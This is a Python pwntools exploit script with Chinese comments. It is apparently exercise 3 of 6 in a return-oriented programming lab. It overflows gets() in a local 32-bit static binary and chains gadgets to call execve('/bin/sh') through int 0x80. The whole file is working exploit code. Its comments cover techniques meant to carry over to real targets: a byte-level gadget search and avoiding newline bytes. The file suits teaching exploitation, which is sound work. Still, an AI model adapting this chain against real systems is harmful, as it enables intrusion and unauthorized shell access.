#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
exp_ret2syscall.py —— 第 3 题：用 gadgets 拼出 execve("/bin/sh", 0, 0)

寄存器约定（i386 通过 int 0x80 进内核）：
    eax = 0x0b   __NR_execve
    ebx = &"/bin/sh"
    ecx = 0
    edx = 0

本题有两个"坑"，都不是靠背 offset 能解决的：

坑 1：找不到干净的 `pop edx; ret`
    ROPgadget 在这个静态 glibc 里扫出 35326 条 gadget，却没有一条是
    `pop edx; ret`。所有 `pop edx` 后面都跟着 `adc byte ptr [ecx], ch ;
    retf` 之类的脏尾巴。于是改为在**机器码字节层面**搜索：
    以 0x5a（pop edx）起、后面若干条无副作用指令内以 ret 收尾。

坑 2：payload 不能含 0x0a
    溢出点是 gets()，遇到换行就截断。而候选 gadget 里
    0x080ac77b（xchg eax, edx; ret）的地址中间字节正好是 0x0a，
    根本发不出去 —— 这是真实利用里极常见的约束。
    最终选中的 0x08094075 在两种约束下都成立。

    0x08094075 : pop edx ; xor eax, eax ; pop edi ; ret
"""
import sys
from common_rop import *

banner("[3/6] ret2syscall —— 借用代码段指令拼系统调用")

BIN = target("ret2syscall")
elf = ELF(BIN, checksec=False)

print(f"[*] 目标二进制 : {BIN}")
print(f"[*] 保护情况   : {elf.checksec()}")
print(f"[*] 静态链接   : {elf.statically_linked}")
print(f"[*] 有 system  : {'system' in elf.symbols}")

sh = elf.symbols["sh"]        # 用符号地址：字符串搜索会先撞上提示语里的子串
print(f"[*] /bin/sh    = {hx(sh)}  (.data)")

off = pad(elf, "vuln", "gets")
print(f"[*] ebp - s    = {hx(off)}，填充 {off + 4} 字节")

# --- 找 gadget ------------------------------------------------------------
rop = ROP(elf)


def g(*insns):
    try:
        return rop.find_gadget(list(insns)).address
    except Exception:
        return None


pop_eax = g("pop eax", "ret")
pop_ecx = g("pop ecx", "ret")
pop_ebx = g("pop ebx", "ret")
int80 = g("int 0x80")

print("    常规检索：")
for nm, val in [("pop eax; ret", pop_eax), ("pop ecx; ret", pop_ecx),
                ("pop ebx; ret", pop_ebx), ("int 0x80", int80)]:
    print(f"      {nm:20s} = {hx(val) if val else 'NOT FOUND'}")

if not (pop_eax and pop_ecx and pop_ebx and int80):
    raise SystemExit("[!] 基础 gadget 不全")

# --- edx 清零 gadget：走机器码扫描 ---------------------------------------
cands = pop_edx_variants(elf)
print(f"\n    `pop edx` 类安全 gadget（地址不含 0x0a）：共 {len(cands)} 个")
for addr, npop, txt in cands[:6]:
    print(f"      {hx(addr)} : {txt}   (需额外 {npop - 1} 个 dword)")

if not cands:
    raise SystemExit("[!] 找不到可用的 pop edx gadget")

edx_g, edx_extra, edx_txt = min(cands, key=lambda t: t[1])   # 优先"最干净"的那个
print(f"[*] 选用 : {hx(edx_g)}  {edx_txt}")

# --- 组装 ROP 链 ----------------------------------------------------------
chain = b"A" * (off + 4)
chain += p32(edx_g) + p32(0) + b"\x90" * (4 * (edx_extra - 1))   # edx = 0，其余 pop 填 NOP
chain += p32(pop_eax) + p32(0x0B)          # eax = __NR_execve
chain += p32(pop_ecx) + p32(0)             # ecx = 0  (argv)
chain += p32(pop_ebx) + p32(sh)            # ebx = &"/bin/sh"
chain += p32(int80)                        # int 0x80

has_nl = b"\x0a" in chain
print(f"\n[*] ROP 链长度 = {len(chain)} 字节，共 {len(chain)//4} 个栈单元")
print(f"[*] payload 含 0x0a : {has_nl}   （必须为 False，否则会被 gets 截断）")
print("[*] 链布局（从低地址到高地址）：")
for i in range(0, len(chain), 4):
    v = u32(chain[i:i + 4].ljust(4, b"\0"))
    tag = ""
    if v == edx_g:
        tag = "<- " + edx_txt
    elif v == pop_eax:
        tag = "<- pop eax; ret"
    elif v == pop_ebx:
        tag = "<- pop ebx; ret"
    elif v == pop_ecx:
        tag = "<- pop ecx; ret"
    elif v == int80:
        tag = "<- int 0x80"
    elif v == sh:
        tag = '<- "/bin/sh" 地址'
    elif v == 0x0B:
        tag = "<- __NR_execve"
    print(f"      [{i//4:02d}] {hx(v)}  {tag}")

io = process(BIN)
print(io.recvline().decode(errors="replace").strip())
deliver(io, chain)
interactive_or_exit(io, sys.argv)
